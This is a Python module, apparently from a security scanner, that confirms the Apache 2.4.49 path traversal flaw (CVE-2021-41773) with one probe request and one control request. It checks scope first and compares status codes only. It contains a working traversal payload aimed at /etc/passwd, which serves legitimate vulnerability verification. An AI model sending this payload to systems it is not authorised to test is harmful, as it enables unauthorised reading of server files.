"""CVE-2021-41773 Apache HTTP Server 2.4.49 path traversal — confirmation only.

Pilot module: NOT wired into CHECK_FUNCS or any route. Mirrors the checks.py
signature ``(finding, inputs, project) -> CheckResult`` so merging later is
mechanical.

Proves: the aliased traversal path answers 200 while an innocuous file in the
same alias answers 403/404 in the same run (the path escaped the alias root).

Deliberately does NOT: read, decode, store or return the fetched file body,
request /etc/passwd content in evidence, attempt CGI execution, or touch any
path other than one fixed traversal probe and one control.
"""
from __future__ import annotations

from dataclasses import replace

PROBE_PATH = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
CONTROL_PATH = "/cgi-bin/udjat-no-such-alias-file"
DENIED = (400, 403, 404)


def _checks():
    from app import checks
    return checks


def _result(finding: dict, verdict: str, summary: str, exchanges, evidence: str = ""):
    c = _checks()
    tail = exchanges[-1] if exchanges else None
    return replace(
        c.CheckResult(verdict, summary, evidence, finding["hostname"], c._now()),
        request_line=tail.request_line if tail else "",
        response_excerpt=tail.response_excerpt if tail else "")


def check_apache_traversal(finding: dict, inputs: dict, project):
    c = _checks()
    base = (inputs.get("url") or f"https://{finding['hostname']}/").strip()
    try:
        c._checked_host(base, project, finding["hostname"])
    except PermissionError as exc:
        return c.CheckResult("error", f"scope refusal: {exc}", "",
                             finding["hostname"], c._now())
    except ValueError as exc:
        return c.CheckResult("error", f"bad URL: {exc}", "",
                             finding["hostname"], c._now())

    root = base.rstrip("/")
    exchanges: list = []
    try:
        probe, _, _ = c._http("GET", root + PROBE_PATH, follow_redirects=False,
                              capture=exchanges)
        control, _, _ = c._http("GET", root + CONTROL_PATH,
                                follow_redirects=False, capture=exchanges)
    except (OSError, ValueError, TimeoutError) as exc:
        return _result(finding, "error", f"request failed: {exc}", exchanges)

    evidence = (f"traversal {PROBE_PATH} -> {probe}; "
                f"control {CONTROL_PATH} -> {control} (statuses only, "
                f"no response body inspected)")
    if probe == 200 and control in DENIED:
        return _result(finding, "confirmed",
                       "aliased traversal path answered 200 while the control "
                       "path was denied — files outside the alias are reachable",
                       exchanges, evidence)
    if probe in DENIED:
        return _result(finding, "not_found",
                       f"traversal path refused ({probe}) — normalisation is "
                       "fixed or the alias is denied by configuration",
                       exchanges, evidence)
    return _result(finding, "inconclusive",
                   "unexpected status pair — a catch-all handler or an "
                   "intermediary may be answering, review the evidence",
                   exchanges, evidence)
